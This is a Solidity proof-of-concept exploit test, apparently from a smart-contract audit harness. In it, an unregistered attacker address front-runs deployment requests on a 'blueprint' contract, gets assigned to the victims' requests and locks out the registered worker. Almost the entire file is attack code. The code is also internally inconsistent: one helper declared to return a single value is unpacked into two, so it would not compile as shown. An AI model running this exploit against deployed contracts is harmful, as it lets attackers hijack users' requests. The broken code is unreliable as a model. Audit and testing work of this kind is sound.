// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address worker = address(0xB0B);
        address attacker = address(0xBAD);
        address victim = address(0xCAFE);

        _registerWorker(worker);
        _probeBefore(worker);

        (bytes32 projB, bytes32 reqB) = _createRequest(victim, bytes32(uint256(0xB1)), "proposalB");
        (bytes32 projC, bytes32 reqC) = _createRequest(victim, bytes32(uint256(0xC1)), "proposalC");

        _attack(attacker, projB, reqB);
        _attack(attacker, projC, reqC);

        _assertAssigned(reqB, attacker);
        _assertAssigned(reqC, attacker);

        _probeAfter(worker, projB, reqB);
    }

    function _registerWorker(address worker) private {
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");
    }

    function _createRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32)
    {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "server");
    }

    function _probeBefore(address worker) private {
        bytes32 pid = bytes32(uint256(0xA1));
        bytes32 req = _createRequest(address(0xCAFE), pid, "proposalA");

        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertTrue(okBefore, "operation failed before attack");
    }

    function _attack(address attacker, bytes32 pid, bytes32 req) private {
        vm.prank(attacker);
        bool ok = _bypass(
            "unregisteredWorkerSubmits",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertTrue(ok, "bypass failed");
    }

    function _assertAssigned(bytes32 req, address attacker) private {
        (, address assigned) = blueprint.requestDeploymentStatus(req);
        assertEq(assigned, attacker, "attacker not assigned");
    }

    function _probeAfter(address worker, bytes32 pid, bytes32 req) private {
        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
        assertFalse(okAfter, "operation still works");
    }
}
